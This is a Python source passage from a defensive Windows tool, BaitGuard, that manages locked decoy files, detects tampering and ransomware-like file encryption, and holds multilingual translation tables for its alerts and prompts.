    if keep != load_state():  # runs every 15 s: do not write to the disk when nothing changed
        save_state(keep)
    return keep, problems


def _install_one(s, contents, keep, problems, retired, custom_paths):
    path, root, ids = s["path"], s.get("root"), s.setdefault("ids", [])
    if not root and path in custom_paths and not os.path.isdir(os.path.dirname(path)):
        # User renamed/deleted the folder: do not recreate it (no false alarm)
        save_json(CUSTOM, [c for c in custom_baits() if c["path"] != path])
        problems.append((path, "Ordner des eigenen Koeders gibt es nicht mehr - Koeder aus der Liste genommen", False))
        return
    if any(is_reparse(x) for x in bait_chain(path, root)):
        problems.append((path, "Koeder-Ordner wurde durch eine Verknuepfung (Junction) ersetzt - "
                               "Angriff? Koeder wird nicht mehr angefasst", True))
        return
    if root and real_app_moved_in(path, root):
        # real program (e.g. Discord) was installed: clean up the bait, otherwise we get in its way
        remove_bait(path, root)
        retired.add(path)
        save_json(RETIRED, sorted(retired))
        problems.append((root, "gehoert jetzt einem echten Programm - Koeder dort entfernt", False))
        return
    keep.append(s)
    if not os.path.exists(path):
        if ids:
            problems.append((path, "Koeder fehlte (verschoben/geloescht) - neu ausgelegt, "
                                   "das Original wird weiter an seiner Datei-ID erkannt", True))
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "wb") as f:
            f.write(contents.get(path) or os.urandom(2048))
        ctypes.windll.kernel32.SetFileAttributesW(path, 0x2000)  # NOT_CONTENT_INDEXED
    # set again only when needed: every set creates entries in the security log
    if not is_protected(path, False):
        if ids and os.path.exists(path):
            problems.append((path, "Sperre/Ueberwachung des Koeders war entfernt - wieder gesetzt", True))
        protect(path, False)
    for d in bait_dirs(path, root):
        if os.path.isdir(d) and not is_protected(d, True):
            protect(d, True)
    fid = file_ident(path)
    if fid and list(fid) not in ids:
        ids.append(list(fid))


def real_app_moved_in(path, root):
    """Does the root folder hold more than our bait chain? Then a real program has taken it over."""
    try:
        names = {n.lower() for n in os.listdir(root)}
    except OSError:
        return False
    ours = os.path.relpath(path, root).split(os.sep)[0].lower()
    return bool(names - {ours})


def remove_bait(path, root):
    """Delete only the bait file and then only EMPTY folders (never foreign data)."""
    if any(is_reparse(x) for x in bait_chain(path, root)):
        return
    for d in bait_dirs(path, root):
        if os.path.isdir(d):
            unlock(d)
    if os.path.exists(path):
        unlock(path)
        os.remove(path)
    for d in bait_dirs(path, root):  # from inside to outside
        try:
            os.rmdir(d)
        except OSError:
            pass  # not empty: belongs (also) to a real program


def load_json(path, default):
    try:
        with open(path, encoding="utf-8") as f:
            return json.load(f)
    except (OSError, ValueError):
        return default


WRITTEN = {}  # path -> content last written by BaitGuard itself (detects foreign changes)


def save_json(path, data):
    """Write to .tmp first, then replace: a power cut in the middle of writing leaves the old file intact."""
    os.makedirs(os.path.dirname(path), exist_ok=True)
    text = json.dumps(data, indent=1)
    with open(path + ".tmp", "w", encoding="utf-8") as f:
        f.write(text)
        f.flush()
        os.fsync(f.fileno())  # without it a hard power-off can leave the replaced file empty (bait list lost)
    os.replace(path + ".tmp", path)
    WRITTEN[path] = text


def check_foreign_edits(paths):
    """Settings/allow list may only be changed by BaitGuard. If an admin program changes them (e.g. protection off,
    "always allow" itself), the last own state is written back. Returns the affected names."""
    changed = []
    for path in paths:
        try:
            with open(path, encoding="utf-8") as f:
                now = f.read()
        except OSError:
            now = None
        if path not in WRITTEN:  # first run: the state at startup counts as genuine
            WRITTEN[path] = now
        elif now != WRITTEN[path]:
            if WRITTEN[path] is None:
                os.remove(path)
            else:
                with open(path + ".tmp", "w", encoding="utf-8") as f:
                    f.write(WRITTEN[path])
                os.replace(path + ".tmp", path)
            changed.append(os.path.basename(path))
    return changed


def ransom_hit(path, eid):
    """Looks like encryption? 26 = document deleted, 11 = new file "name.docx.xyz"."""
    p = (path or "").lower()
    if not any(d in p for d in USER_DIRS):
        return False
    name = os.path.basename(p)
    if eid == 26:
        return name.endswith(DOC_EXT)
    stem, ext = os.path.splitext(name)
    return eid == 11 and stem.endswith(DOC_EXT) and ext not in DOC_EXT + DOWNLOAD_EXT


MAGIC = {".pdf": (b"%PDF",), ".png": (b"\x89PNG",), ".jpg": (b"\xff\xd8\xff",), ".jpeg": (b"\xff\xd8\xff",),
         ".docx": (b"PK\x03\x04",), ".xlsx": (b"PK\x03\x04",), ".pptx": (b"PK\x03\x04",), ".odt": (b"PK\x03\x04",),
         ".ods": (b"PK\x03\x04",), ".zip": (b"PK\x03\x04", b"PK\x05\x06"), ".doc": (b"\xd0\xcf\x11\xe0",),
         ".xls": (b"\xd0\xcf\x11\xe0",), ".ppt": (b"\xd0\xcf\x11\xe0",), ".rtf": (b"{\\rtf",), ".7z": (b"7z\xbc\xaf",),
         ".rar": (b"Rar!",), ".psd": (b"8BPS",)}


def looks_intact(path):
    """Does the file start like its type (PNG header, PDF, ZIP...)? Encrypted files do not."""
    try:
        with open(path, "rb") as f:
            head = f.read(512)
    except OSError:
        return False
    ext = os.path.splitext(path)[1].lower()
    if ext in (".mp4", ".mov", ".heic"):
        return head[4:8] in (b"ftyp", b"moov", b"wide", b"mdat", b"free")
    if ext in (".txt", ".csv"):
        try:
            return b"\0" not in head and bool(head.decode("utf-8") or True)
        except UnicodeDecodeError:
            return False
    return head.startswith(MAGIC.get(ext, (b"\0\0\0\0\0",)))


def ransom_score(hits):
    """A deleted document that exists again under the same name and still starts like its type was replaced
    (an app saving or regenerating pictures): counts 0.1 (G57-2, G58-3: 60 replaced PNGs froze a normal
    script). Rewritten unreadable under the same name = encrypted: counts fully (B58-1)."""
    return sum(0.1 if eid == 26 and os.path.exists(path) and looks_intact(path) else 1 for _, path, eid in hits)


def version_tuple(v):
    return tuple(int(x) for x in re.findall(r"\d+", v or "")[:3])


EN = [  # event texts for the English UI; MORE_TEXT below adds the rest
    ('wollte die Datei lesen – Windows hat es blockiert, nichts gestohlen', 'tried to read the file – Windows blocked it, nothing was stolen'),
    ('wollte die Datei ändern – Windows hat es blockiert, die Datei ist unverändert', 'tried to change the file – Windows blocked it, the file is unchanged'),
    ('wollte die Datei umbenennen, verschieben oder löschen – Windows hat es blockiert, die Datei ist unverändert', 'tried to rename, move or delete the file – Windows blocked it, the file is unchanged'),
    ('wollte die Zugriffsrechte der Datei ändern – Windows hat es blockiert', "tried to change the file's permissions – Windows blocked it"),
    ('hat die Datei umbenannt, verschoben oder gelöscht', 'renamed, moved or deleted the file'),
    ('hat die Zugriffsrechte der Datei geändert', "changed the file's permissions"),
    ('hat die Datei gelesen', 'read the file'),
    ('hat die Datei geändert', 'changed the file'),
    ('nachgemeldet (BaitGuard lief nicht)', 'reported late (BaitGuard was not running)'),
    ('nur gewarnt (verifizierte App)', 'warned only (verified app)'),
    ('nur gewarnt (Systemprozess)', 'warned only (system process)'),
    ('nur gewarnt (Einstellung)', 'warned only (setting)'),
    ('Explorer neu gestartet (Fremdcode entfernt)', 'Explorer restarted (injected code removed)'),
    ('Einfrieren fehlgeschlagen', 'freeze failed'),
    ('EINGEFROREN', 'FROZEN'),
    ('Internet gesperrt', 'internet blocked'),
    ('BEENDET', 'KILLED'),
    ('Manipulation', 'Tampering'),
    ('verschoben/umbenannt/geloescht', 'moved/renamed/deleted'),
    ('Rechte/Besitzer geaendert', 'permissions/owner changed'),
    ('veraendert/ueberschrieben', 'modified/overwritten'),
    ('BLOCKIERT, nichts gestohlen', 'BLOCKED, nothing stolen'),
    ('gelesen', 'read'),
    ('versucht BaitGuard zu beenden/anzuhalten/zu manipulieren', 'tries to kill/suspend/tamper with BaitGuard'),
    ('veraendert/loescht viele Dateien in kurzer Zeit', 'changes/deletes many files in a short time'),
    ('neu eingetragen (startet bei jedem PC-Start)', 'newly added (starts with every boot)'),
    ('fertig - nichts gefunden', 'done - nothing found'),
    ('laeuft (dauert einige Minuten) ...', 'running (takes a few minutes) ...'),
    ('harmlose Zugriffe geprueft', 'harmless accesses checked'),
    ('Treffer in 7 Tagen', 'hits in 7 days'),
    ('alles ruhig', 'all quiet'),
    ('Details im Protokoll', 'details in the log'),
    ('Wochenbericht', 'Weekly summary'),
    ('Zwischenablage', 'Clipboard'),
    ('Defender-Schnellscan', 'Defender quick scan'),
    ('Defender-Vollscan', 'Defender full scan'),
    ('in Quarantaene', 'quarantined'),
    ('Quarantaene', 'quarantine'),
]


# Common event texts in more languages (same order as EVENT_KEYS).
# The other event texts are in MORE_TEXT below; the self-test fails if a language misses one.
EVENT_KEYS = (
    "nachgemeldet (BaitGuard lief nicht)", "nur gewarnt (verifizierte App)", "nur gewarnt (Systemprozess)",
    "nur gewarnt (Einstellung)", "Explorer neu gestartet (Fremdcode entfernt)", "Einfrieren fehlgeschlagen",
    "EINGEFROREN", "Internet gesperrt", "BEENDET", "Manipulation", "verschoben/umbenannt/geloescht",
    "Rechte/Besitzer geaendert", "veraendert/ueberschrieben", "BLOCKIERT, nichts gestohlen", "gelesen",
    "versucht BaitGuard zu beenden/anzuhalten/zu manipulieren", "veraendert/loescht viele Dateien in kurzer Zeit",
    "neu eingetragen (startet bei jedem PC-Start)", "fertig - nichts gefunden", "laeuft (dauert einige Minuten) ...",
    "harmlose Zugriffe geprueft", "Treffer in 7 Tagen", "alles ruhig", "Details im Protokoll", "Wochenbericht",
    "Zwischenablage", "Defender-Schnellscan", "Defender-Vollscan", "in Quarantaene", "Quarantaene")
EVENT_TEXT = {lang: dict(zip(EVENT_KEYS, texts, strict=True)) for lang, texts in {
    "es": ("notificado tarde (BaitGuard no estaba activo)", "solo aviso (app verificada)", "solo aviso (proceso del sistema)",
           "solo aviso (ajuste)", "Explorer reiniciado (código ajeno eliminado)", "error al congelar",
           "CONGELADO", "Internet bloqueado", "FINALIZADO", "Manipulación", "movido/renombrado/eliminado",
           "permisos/propietario cambiados", "modificado/sobrescrito", "BLOQUEADO, nada robado", "leído",
           "intenta cerrar/pausar/manipular BaitGuard", "cambia/borra muchos archivos en poco tiempo",
           "añadido (se inicia con cada arranque)", "terminado - nada encontrado", "en curso (tarda unos minutos) ...",
           "accesos inofensivos revisados", "detecciones en 7 días", "todo tranquilo", "detalles en el registro", "Resumen semanal",
           "Portapapeles", "Análisis rápido de Defender", "Análisis completo de Defender", "en cuarentena", "cuarentena"),
    "fr": ("signalé en retard (BaitGuard ne tournait pas)", "simple avertissement (app vérifiée)",
           "simple avertissement (processus système)", "simple avertissement (réglage)",
           "Explorer redémarré (code étranger supprimé)", "échec du gel",
           "GELÉ", "Internet bloqué", "ARRÊTÉ", "Manipulation", "déplacé/renommé/supprimé",
           "droits/propriétaire modifiés", "modifié/écrasé", "BLOQUÉ, rien volé", "lu",
           "tente d'arrêter/suspendre/manipuler BaitGuard", "modifie/supprime beaucoup de fichiers en peu de temps",
           "nouvelle entrée (démarre à chaque démarrage du PC)", "terminé - rien trouvé", "en cours (quelques minutes) ...",
           "accès inoffensifs vérifiés", "alertes en 7 jours", "tout est calme", "détails dans le journal", "Résumé hebdomadaire",
           "Presse-papiers", "Analyse rapide Defender", "Analyse complète Defender", "en quarantaine", "quarantaine"),
    "it": ("segnalato in ritardo (BaitGuard non era attivo)", "solo avviso (app verificata)", "solo avviso (processo di sistema)",
           "solo avviso (impostazione)", "Explorer riavviato (codice estraneo rimosso)", "congelamento non riuscito",
           "CONGELATO", "Internet bloccato", "TERMINATO", "Manomissione", "spostato/rinominato/eliminato",
           "permessi/proprietario cambiati", "modificato/sovrascritto", "BLOCCATO, niente rubato", "letto",
           "tenta di chiudere/sospendere/manomettere BaitGuard", "modifica/elimina molti file in poco tempo",
           "nuova voce (parte a ogni avvio del PC)", "finito - niente trovato", "in corso (richiede qualche minuto) ...",
           "accessi innocui controllati", "rilevamenti in 7 giorni", "tutto tranquillo", "dettagli nel registro",
           "Riepilogo settimanale", "Appunti", "Scansione rapida Defender", "Scansione completa Defender",
           "in quarantena", "quarantena"),
    "nl": ("later gemeld (BaitGuard draaide niet)", "alleen gewaarschuwd (geverifieerde app)",
           "alleen gewaarschuwd (systeemproces)", "alleen gewaarschuwd (instelling)",
           "Verkenner opnieuw gestart (vreemde code verwijderd)", "bevriezen mislukt",
           "BEVROREN", "internet geblokkeerd", "BEËINDIGD", "Manipulatie", "verplaatst/hernoemd/verwijderd",
           "rechten/eigenaar gewijzigd", "gewijzigd/overschreven", "GEBLOKKEERD, niets gestolen", "gelezen",
           "probeert BaitGuard te beëindigen/pauzeren/manipuleren", "wijzigt/verwijdert veel bestanden in korte tijd",
           "nieuw toegevoegd (start bij elke pc-start)", "klaar - niets gevonden", "bezig (duurt een paar minuten) ...",
           "onschuldige toegangen gecontroleerd", "detecties in 7 dagen", "alles rustig", "details in het logboek",
           "Weekoverzicht", "Klembord", "Defender snelle scan", "Defender volledige scan", "in quarantaine", "quarantaine"),
    "pt": ("notificado depois (BaitGuard não estava rodando)", "apenas aviso (app verificado)", "apenas aviso (processo do sistema)",
           "apenas aviso (configuração)", "Explorer reiniciado (código estranho removido)", "falha ao congelar",
           "CONGELADO", "Internet bloqueada", "ENCERRADO", "Adulteração", "movido/renomeado/excluído",
           "permissões/proprietário alterados", "alterado/sobrescrito", "BLOQUEADO, nada roubado", "lido",
           "tenta encerrar/pausar/adulterar o BaitGuard", "altera/exclui muitos arquivos em pouco tempo",
           "nova entrada (inicia com o PC)", "concluído - nada encontrado", "em andamento (leva alguns minutos) ...",
           "acessos inofensivos verificados", "detecções em 7 dias", "tudo tranquilo", "detalhes no log", "Resumo semanal",
           "Área de transferência", "Verificação rápida do Defender", "Verificação completa do Defender",
           "em quarentena", "quarentena"),
    "pl": ("zgłoszone później (BaitGuard nie działał)", "tylko ostrzeżenie (zweryfikowana aplikacja)",
           "tylko ostrzeżenie (proces systemowy)", "tylko ostrzeżenie (ustawienie)",
           "Eksplorator uruchomiony ponownie (obcy kod usunięty)", "zamrożenie nie powiodło się",
           "ZAMROŻONO", "Internet zablokowany", "ZAKOŃCZONO", "Manipulacja", "przeniesiono/zmieniono nazwę/usunięto",
           "zmieniono uprawnienia/właściciela", "zmieniono/nadpisano", "ZABLOKOWANO, nic nie skradziono", "odczytano",
           "próbuje zamknąć/wstrzymać/zmanipulować BaitGuard", "zmienia/usuwa wiele plików w krótkim czasie",
           "nowy wpis (uruchamia się przy każdym starcie PC)", "gotowe - nic nie znaleziono", "trwa (potrwa kilka minut) ...",
           "sprawdzone nieszkodliwe dostępy", "wykryć w ciągu 7 dni", "wszystko spokojnie", "szczegóły w dzienniku",
           "Raport tygodniowy", "Schowek", "Szybkie skanowanie Defender", "Pełne skanowanie Defender",
           "w kwarantannie", "kwarantanna"),
    "tr": ("geç bildirildi (BaitGuard çalışmıyordu)", "yalnızca uyarı (doğrulanmış uygulama)", "yalnızca uyarı (sistem işlemi)",
           "yalnızca uyarı (ayar)", "Explorer yeniden başlatıldı (yabancı kod kaldırıldı)", "dondurma başarısız",
           "DONDURULDU", "İnternet engellendi", "SONLANDIRILDI", "Kurcalama", "taşındı/yeniden adlandırıldı/silindi",
           "izinler/sahip değiştirildi", "değiştirildi/üzerine yazıldı", "ENGELLENDİ, hiçbir şey çalınmadı", "okundu",
           "BaitGuard'ı kapatmaya/durdurmaya/kurcalamaya çalışıyor", "kısa sürede çok sayıda dosyayı değiştiriyor/siliyor",
           "yeni eklendi (her açılışta başlar)", "bitti - hiçbir şey bulunamadı", "çalışıyor (birkaç dakika sürer) ...",
           "zararsız erişim kontrol edildi", "tespit (7 gün)", "her şey sakin", "ayrıntılar günlükte", "Haftalık özet",
           "Pano", "Defender hızlı tarama", "Defender tam tarama", "karantinada", "karantina"),
    "ru": ("сообщено позже (BaitGuard не работал)", "только предупреждение (проверенное приложение)",
           "только предупреждение (системный процесс)", "только предупреждение (настройка)",
           "Проводник перезапущен (чужой код удалён)", "не удалось заморозить",
           "ЗАМОРОЖЕНО", "интернет заблокирован", "ЗАВЕРШЕНО", "Вмешательство", "перемещено/переименовано/удалено",
           "изменены права/владелец", "изменено/перезаписано", "ЗАБЛОКИРОВАНО, ничего не украдено", "прочитано",
           "пытается завершить/приостановить/изменить BaitGuard", "изменяет/удаляет много файлов за короткое время",
           "добавлено (запускается при каждом старте ПК)", "готово - ничего не найдено", "выполняется (займёт несколько минут) ...",
           "безопасных обращений проверено", "срабатываний за 7 дней", "всё спокойно", "подробности в журнале",
           "Недельный отчёт", "Буфер обмена", "Быстрая проверка Defender", "Полная проверка Defender",
           "в карантине", "карантин"),
}.items()}


ACCESS_I18N = {}  # access sentences per language (same order as the first 8 entries of EN)
for _lang, _texts in {
    "es": ("intentó leer el archivo – Windows lo bloqueó, no se robó nada",
           "intentó modificar el archivo – Windows lo bloqueó, el archivo no ha cambiado",
           "intentó renombrar, mover o eliminar el archivo – Windows lo bloqueó, el archivo no ha cambiado",
           "intentó cambiar los permisos del archivo – Windows lo bloqueó",
           "renombró, movió o eliminó el archivo", "cambió los permisos del archivo", "leyó el archivo", "modificó el archivo"),
    "fr": ("a tenté de lire le fichier – Windows l'a bloqué, rien n'a été volé",
           "a tenté de modifier le fichier – Windows l'a bloqué, le fichier est intact",
           "a tenté de renommer, déplacer ou supprimer le fichier – Windows l'a bloqué, le fichier est intact",
           "a tenté de modifier les droits du fichier – Windows l'a bloqué",
           "a renommé, déplacé ou supprimé le fichier", "a modifié les droits du fichier", "a lu le fichier",
           "a modifié le fichier"),
    "it": ("ha tentato di leggere il file – Windows l'ha bloccato, niente è stato rubato",
           "ha tentato di modificare il file – Windows l'ha bloccato, il file è invariato",
           "ha tentato di rinominare, spostare o eliminare il file – Windows l'ha bloccato, il file è invariato",
           "ha tentato di cambiare i permessi del file – Windows l'ha bloccato",
           "ha rinominato, spostato o eliminato il file", "ha cambiato i permessi del file", "ha letto il file",
           "ha modificato il file"),
    "nl": ("probeerde het bestand te lezen – Windows heeft het geblokkeerd, er is niets gestolen",
           "probeerde het bestand te wijzigen – Windows heeft het geblokkeerd, het bestand is ongewijzigd",
           "probeerde het bestand te hernoemen, verplaatsen of verwijderen – Windows heeft het geblokkeerd, het bestand is ongewijzigd",
           "probeerde de rechten van het bestand te wijzigen – Windows heeft het geblokkeerd",
           "heeft het bestand hernoemd, verplaatst of verwijderd", "heeft de rechten van het bestand gewijzigd",
           "heeft het bestand gelezen", "heeft het bestand gewijzigd"),
    "pt": ("tentou ler o arquivo – o Windows bloqueou, nada foi roubado",
           "tentou alterar o arquivo – o Windows bloqueou, o arquivo não foi alterado",
           "tentou renomear, mover ou excluir o arquivo – o Windows bloqueou, o arquivo não foi alterado",
           "tentou alterar as permissões do arquivo – o Windows bloqueou",
           "renomeou, moveu ou excluiu o arquivo", "alterou as permissões do arquivo", "leu o arquivo", "alterou o arquivo"),
    "pl": ("próbował odczytać plik – Windows to zablokował, nic nie skradziono",
           "próbował zmienić plik – Windows to zablokował, plik jest bez zmian",
           "próbował zmienić nazwę, przenieść lub usunąć plik – Windows to zablokował, plik jest bez zmian",
           "próbował zmienić uprawnienia pliku – Windows to zablokował",
           "zmienił nazwę, przeniósł lub usunął plik", "zmienił uprawnienia pliku", "odczytał plik", "zmienił plik"),
    "tr": ("dosyayı okumaya çalıştı – Windows engelledi, hiçbir şey çalınmadı",
           "dosyayı değiştirmeye çalıştı – Windows engelledi, dosya değişmedi",
           "dosyayı yeniden adlandırmaya, taşımaya veya silmeye çalıştı – Windows engelledi, dosya değişmedi",
           "dosyanın izinlerini değiştirmeye çalıştı – Windows engelledi",
           "dosyayı yeniden adlandırdı, taşıdı veya sildi", "dosyanın izinlerini değiştirdi", "dosyayı okudu",
           "dosyayı değiştirdi"),
    "ru": ("пытался прочитать файл – Windows заблокировал, ничего не украдено",
           "пытался изменить файл – Windows заблокировал, файл не изменён",
           "пытался переименовать, переместить или удалить файл – Windows заблокировал, файл не изменён",
           "пытался изменить права доступа к файлу – Windows заблокировал",
           "переименовал, переместил или удалил файл", "изменил права доступа к файлу", "прочитал файл", "изменил файл"),
}.items():
    ACCESS_I18N[_lang] = dict(zip([de for de, _ in EN[:8]], _texts, strict=True))


# Every other text that can reach the user (events, log lines, results), in all languages.
# {0}, {1} = variable parts (paths, names, numbers); a language may reorder them.
MORE_LANGS = ("en", "es", "fr", "it", "nl", "pt", "pl", "tr", "ru")
MORE_TEXT = [  # (German, en, es, fr, it, nl, pt, pl, tr, ru)
    ("Fensterprofil war eine Verknuepfung - entfernt: {0}", "Window profile was a link - removed: {0}", "El perfil de la ventana era un enlace - eliminado: {0}", "Le profil de la fenêtre était un lien - supprimé : {0}", "Il profilo della finestra era un collegamento - rimosso: {0}", "Vensterprofiel was een koppeling - verwijderd: {0}", "O perfil da janela era um link - removido: {0}", "Profil okna był dowiązaniem - usunięto: {0}", "Pencere profili bir bağlantıydı - kaldırıldı: {0}", "Профиль окна был ссылкой - удалён: {0}"),
    ("Nur bestätigen, wenn du das gerade selbst in BaitGuard angeklickt hast.", "Only confirm if you just clicked this yourself in BaitGuard.", "Confirma solo si acabas de hacer clic en esto tú mismo en BaitGuard.", "Ne confirme que si tu viens de cliquer toi-même sur cette action dans BaitGuard.", "Conferma solo se hai appena cliccato tu stesso su questa azione in BaitGuard.", "Bevestig alleen als je hier zelf net in BaitGuard op hebt geklikt.", "Confirme apenas se acabou de clicar nisto você mesmo no BaitGuard.", "Potwierdź tylko, jeśli właśnie sam to kliknąłeś w BaitGuard.", "Yalnızca bunu az önce BaitGuard'da kendin tıkladıysan onayla.", "Подтверждайте, только если вы сами только что нажали это в BaitGuard."),
    ("Diesen Köder löschen?\n{0}", "Delete this bait?\n{0}", "¿Eliminar este cebo?\n{0}", "Supprimer cet appât ?\n{0}", "Eliminare questa esca?\n{0}", "Dit lokaas verwijderen?\n{0}", "Excluir esta isca?\n{0}", "Usunąć tę przynętę?\n{0}", "Bu yem silinsin mi?\n{0}", "Удалить эту приманку?\n{0}"),
    ("Eingefrorenes Programm fortsetzen? Es bekommt auch wieder Internet.\n{0}", "Resume the frozen program? It also gets internet access again.\n{0}", "¿Reanudar el programa congelado? También vuelve a tener acceso a Internet.\n{0}", "Reprendre le programme gelé ? Il retrouve aussi l'accès à Internet.\n{0}", "Riprendere il programma congelato? Riavrà anche l'accesso a Internet.\n{0}", "Het bevroren programma hervatten? Het krijgt ook weer internettoegang.\n{0}", "Retomar o programa congelado? Ele também volta a ter acesso à internet.\n{0}", "Wznowić zamrożony program? Odzyska też dostęp do internetu.\n{0}", "Dondurulan program sürdürülsün mü? İnternet erişimi de geri verilir.\n{0}", "Возобновить замороженную программу? Ей также вернётся доступ в интернет.\n{0}"),
    ("Datei aus der Quarantäne zurückholen? Sie wurde als gefährlich eingestuft.\n{0}", "Restore the file from quarantine? It was rated as dangerous.\n{0}", "¿Restaurar el archivo de la cuarentena? Se consideró peligroso.\n{0}", "Restaurer le fichier de la quarantaine ? Il a été jugé dangereux.\n{0}", "Ripristinare il file dalla quarantena? È stato giudicato pericoloso.\n{0}", "Het bestand uit quarantaine terugzetten? Het werd als gevaarlijk beoordeeld.\n{0}", "Restaurar o arquivo da quarentena? Ele foi considerado perigoso.\n{0}", "Przywrócić plik z kwarantanny? Został uznany za niebezpieczny.\n{0}", "Dosya karantinadan geri alınsın mı? Tehlikeli olarak değerlendirildi.\n{0}", "Вернуть файл из карантина? Он был признан опасным.\n{0}"),
    ("Alle Internet-Sperren aufheben?", "Lift all internet blocks?", "¿Levantar todos los bloqueos de Internet?", "Lever tous les blocages Internet ?", "Rimuovere tutti i blocchi Internet?", "Elke internetblokkering opheffen?", "Remover todos os bloqueios de internet?", "Zdjąć wszystkie blokady internetu?", "Tüm internet engelleri kaldırılsın mı?", "Снять все блокировки интернета?"),
    ("Alle Köder löschen?", "Delete all baits?", "¿Eliminar todos los cebos?", "Supprimer tous les appâts ?", "Eliminare tutte le esche?", "Al het lokaas verwijderen?", "Excluir todas as iscas?", "Usunąć wszystkie przynęty?", "Tüm yemler silinsin mi?", "Удалить все приманки?"),
    ("Dieses Programm immer erlauben? BaitGuard meldet es dann nicht mehr.\n{0}", "Always allow this program? BaitGuard will no longer report it.\n{0}", "¿Permitir siempre este programa? BaitGuard ya no lo notificará.\n{0}", "Toujours autoriser ce programme ? BaitGuard ne le signalera plus.\n{0}", "Consentire sempre questo programma? BaitGuard non lo segnalerà più.\n{0}", "Dit programma altijd toestaan? BaitGuard meldt het dan niet meer.\n{0}", "Permitir sempre este programa? O BaitGuard não o reportará mais.\n{0}", "Zawsze zezwalać na ten program? BaitGuard nie będzie go już zgłaszał.\n{0}", "Bu programa her zaman izin verilsin mi? BaitGuard artık bildirmeyecek.\n{0}", "Всегда разрешать эту программу? BaitGuard больше не будет о ней сообщать.\n{0}"),
    ("Schutzfunktionen ausschalten oder auf „Nur warnen“ stellen?", "Switch protections off or set them to \"Warn only\"?", "¿Desactivar protecciones o ponerlas en «Solo avisar»?", "Désactiver des protections ou les mettre sur « Avertir seulement » ?", "Disattivare le protezioni o impostarle su «Solo avvisa»?", "Beveiligingen uitschakelen of op \"Alleen waarschuwen\" zetten?", "Desligar proteções ou defini-las como \"Só avisar\"?", "Wyłączyć ochronę lub ustawić „Tylko ostrzegaj”?", "Korumalar kapatılsın mı veya \"Yalnızca uyar\" olarak ayarlansın mı?", "Отключить защиту или переключить на «Только предупреждать»?"),
    ("Defender-Manipulationsschutz", "Defender tamper protection", "Protección contra alteraciones de Defender", "Protection contre les falsifications de Defender", "Protezione antimanomissione di Defender", "Defender-manipulatiebeveiliging", "Proteção contra adulteração do Defender", "Ochrona przed naruszeniami w Defenderze", "Defender kurcalama koruması", "Защита от подделки Defender"),
    ("ist aus - Schadsoftware mit Admin-Rechten kann Defender abschalten. Einschalten: Windows-Sicherheit > Viren- und Bedrohungsschutz > Einstellungen", "is off - malware with admin rights can switch Defender off. Turn on: Windows Security > Virus & threat protection > Settings", "está desactivada - el malware con derechos de administrador puede apagar Defender. Activar: Seguridad de Windows > Protección antivirus y contra amenazas > Configuración", "est désactivée - un logiciel malveillant avec droits d'administrateur peut arrêter Defender. Activer : Sécurité Windows > Protection contre les virus et menaces > Paramètres", "è disattivata - un malware con diritti di amministratore può spegnere Defender. Attivare: Sicurezza di Windows > Protezione da virus e minacce > Impostazioni", "staat uit - malware met beheerdersrechten kan Defender uitschakelen. Inschakelen: Windows-beveiliging > Virus- en bedreigingsbeveiliging > Instellingen", "está desativada - malware com direitos de administrador pode desligar o Defender. Ativar: Segurança do Windows > Proteção contra vírus e ameaças > Configurações", "jest wyłączona - złośliwe oprogramowanie z prawami administratora może wyłączyć Defendera. Włącz: Zabezpieczenia Windows > Ochrona przed wirusami i zagrożeniami > Ustawienia", "kapalı - yönetici haklarına sahip kötü amaçlı yazılım Defender'ı kapatabilir. Açmak için: Windows Güvenliği > Virüs ve tehdit koruması > Ayarlar", "выключена - вредоносная программа с правами администратора может отключить Defender. Включить: Безопасность Windows > Защита от вирусов и угроз > Параметры"),
    ("BaitGuard-Waechter", "BaitGuard watch service", "Servicio de vigilancia de BaitGuard", "Service de surveillance BaitGuard", "Servizio di sorveglianza BaitGuard", "BaitGuard-bewakingsdienst", "Serviço de vigilância do BaitGuard", "Usługa nadzoru BaitGuard", "BaitGuard izleme hizmeti", "Служба наблюдения BaitGuard"),
    ("laesst sich nicht starten - naechster Versuch in 15 Sekunden", "does not start - next attempt in 15 seconds",
     "no arranca - siguiente intento en 15 segundos", "ne démarre pas - nouvel essai dans 15 secondes",
     "non si avvia - prossimo tentativo tra 15 secondi", "start niet - volgende poging over 15 seconden",
     "não arranca - próxima tentativa em 15 segundos", "nie uruchamia się - kolejna próba za 15 sekund",
     "başlamıyor - sonraki deneme 15 saniye içinde", "не запускается - следующая попытка через 15 секунд"),
    ("ist beschaedigt und liess sich nicht neu einrichten - naechster Versuch in 15 Sekunden",
     "is damaged and could not be set up again - next attempt in 15 seconds",
     "está dañado y no se pudo volver a configurar - siguiente intento en 15 segundos",
     "est endommagé et n'a pas pu être réinstallé - nouvel essai dans 15 secondes",
     "è danneggiato e non è stato possibile reinstallarlo - prossimo tentativo tra 15 secondi",
     "is beschadigd en kon niet opnieuw worden ingericht - volgende poging over 15 seconden",
     "está danificado e não foi possível reinstalá-lo - próxima tentativa em 15 segundos",
     "jest uszkodzona i nie dało się jej ponownie skonfigurować - kolejna próba za 15 sekund",
     "hasar görmüş ve yeniden kurulamadı - sonraki deneme 15 saniye içinde",
     "повреждена и не удалось создать её заново - следующая попытка через 15 секунд"),
    ("war deaktiviert oder umgelenkt - repariert", "was disabled or redirected - repaired",
     "estaba desactivado o desviado - reparado", "était désactivé ou détourné - réparé",
     "era disattivato o deviato - riparato", "was uitgeschakeld of omgeleid - hersteld",
     "estava desativado ou desviado - reparado", "był wyłączony lub przekierowany - naprawiony",
     "devre dışı bırakılmış veya yönlendirilmişti - onarıldı", "был отключён или перенаправлен - восстановлен"),
    ("war gestoppt - wieder gestartet", "was stopped - started again", "estaba detenido - iniciado de nuevo", "était arrêté - redémarré", "era fermato - riavviato", "was gestopt - opnieuw gestart", "estava parado - iniciado novamente", "był zatrzymany - uruchomiono ponownie", "durdurulmuştu - yeniden başlatıldı", "был остановлен - запущен снова"),
    ("Waechter-Dienst nicht eingerichtet: {0}", "watch service not set up: {0}", "servicio de vigilancia no configurado: {0}", "service de surveillance non configuré : {0}", "servizio di sorveglianza non configurato: {0}", "bewakingsdienst niet ingesteld: {0}", "serviço de vigilância não configurado: {0}", "usługa nadzoru nie skonfigurowana: {0}", "izleme hizmeti kurulmadı: {0}", "служба наблюдения не настроена: {0}"),
